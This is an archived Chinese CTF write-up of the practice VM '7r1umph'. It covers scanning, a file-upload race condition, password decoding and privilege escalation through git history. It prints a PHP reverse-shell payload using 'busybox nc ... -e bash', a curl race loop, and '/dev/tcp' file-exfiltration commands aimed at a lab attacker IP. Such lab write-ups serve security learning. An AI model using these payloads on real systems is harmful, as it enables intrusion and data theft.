---
title: 群友靶机之7r1umph
author: cyl-love
blog_name: cyl 的知识库
blog_url: https://cyl-love.github.io/
source_url: https://cyl-love.github.io/posts/47096.html
published_at: '2025-12-24'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: Web 安全、CTF 与渗透测试学习笔记
license: 版权归原作者所有
content_hash: sha256:41beaee212b0381f79be72afa13150423a91ad40bc5f1fc8103c184ece295da7
---

> **原文标题**：群友靶机之7r1umph
> **作者 / 博客**：cyl-love（[cyl 的知识库](https://cyl-love.github.io/)）
> **原文链接**：<https://cyl-love.github.io/posts/47096.html>
> **发布日期**：2025-12-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

获取靶机地址：https://maze-sec.com/

QQ群：`660930334`

# 配置：

```mysql
靶机用VirtualBox制作，VMware导入可能网卡不兼容
用户:todd 密码:qq660930334
1. 启动虚拟机时按`e`键进入GRUB编辑模式
2. 修改启动参数：将`ro`改为`rw single init=/bin/bash`
3. 按Ctrl+X启动进入单用户模式
vim /etc/network/interfaces
allow-hotplug ens33
iface ens33 inet dhcp

ip link set ens33 up
dhclient ens33

reboot -f
```

# 端口扫描

![image-20251224205102268](./images/01.webp)

```
依旧是22,80端口
```

# 目录扫描

![image-20251213172111329](./images/02.webp)

```gdscript3
index.php有一个上传口，/upload和/tmp是可访问文件目录口，/info.php是php的phpinfo，抓包走一遍文件上传逻辑
```

![image-20251213173648047](./images/03.webp)

![image-20251213173657998](./images/04.webp)

```gdscript3
文件上传的时候没啥限制，发现上传之后会在upload上但是后缀名加成.dsz,也会出现在/tmp上但是再点击的时候，就显示404，该文件也消失掉了，那思路应该就是这里了文件上传会短时间的到临时目录上，这时候条件竞争让文件解析，反弹shell，
```

# 条件竞争反弹shell

![image-20251213180807658](./images/05.webp)

```
在这里构造的反弹shell的php代码要注意info中的禁用函数，不然效果不是很好，想到了用exec但是还是一直不行，看了这个博客才反弹出来的。
```

[7r1umph 靶机渗透测试报告 (Write-up)](<https://7r1umph.top/post/7r1umph> -ba-ji-shen-tou-ce-shi-bao-gao- (Write-up).html#1.-目标信息)

```
<?php
exec("busybox nc 192.168.44.128 4444 -e bash");
?>
```

```
同时一直访问，和设置监听端口就好了
for i in $(seq 1000);do curl -s http://192.168.44.148/tmp/shell.php ;done
nc -lvnp 4444
```

![image-20251213180549551](./images/06.webp)

![image-20251213181107473](./images/07.webp)

# 权限提升

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

```
发现有个用户welcome，接下来就是翻翻模式了,发现有个文件和图片先看看文件，这里显示乱码，终端问题，先看图片去了
```

![image-20251213181650460](./images/08.webp)

![image-20251213181701630](./images/09.webp)

![image-20251213181752952](./images/10.webp)

![image-20251213182014524](./images/11.webp)

```
cat yeyeye.png > /dev/tcp/192.168.44.128/4444
nc -lvnp 4444 > yeyeye.png
```

![yeyeye](./images/12.webp)

```
感觉像一种编码的符号，思路是用户密码是不是被加密了，进这个dcode.fr里面chiffres-symbol找，看看有没有相应的编码方式--Chiffre Dorabella yecongdong
```

![image-20251213183513878](./images/13.webp)

# 权限再提升

```
ssh welcome@192.168.44.143  yecongdong
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![image-20251213190322163](./images/14.webp)

![image-20251213184605556](./images/15.webp)

![image-20251213184640035](./images/16.webp)

```
怀疑点一个是.git，一个是RegView.sh,这个脚本是一个学习正则的，tmux终端真的难用又不能滚轮啥的好麻烦
```

![image-20251213184900788](./images/17.webp)

```
cat RegView.sh > /dev/tcp/192.168.44.128/4444
nc -lvnp 4444 > RegView.sh
```

![image-20251213190005371](./images/18.webp)

```
输入yeyeye，就去执行yeyeye。构造恶意文件yeyeye去执行？也没有存在配置不当的SUID文件，回头看看.git再来
```

![image-20251213191059903](./images/19.webp)

```
查看添加的soure2.txt文件，拿到root凭证
```

![image-20251213191454622](./images/20.webp)

![image-20251213191603224](./images/21.webp)

# 总结

```
在反弹shell一直打不通的时候想找其他语句来着，结果找到了wp[7r1umph 靶机渗透测试报告
(Write-up)](https://7r1umph.top/post/7r1umph -ba-ji-shen-tou-ce-shi-bao-gao- (Write-up).html#1.-目标信息)，还有群主的讲解视频

https://www.bilibili.com/video/BV1QodBYCE9t/?share_source=copy_web&vd_source=46dcac097257d547144350b30f96978c，就不是纯自己做的了。总体来说还好吧条件竞争-->Dorabella编码--->git历史命令，但是没有想到guess的md5就是root的密码，还是太超模了
```
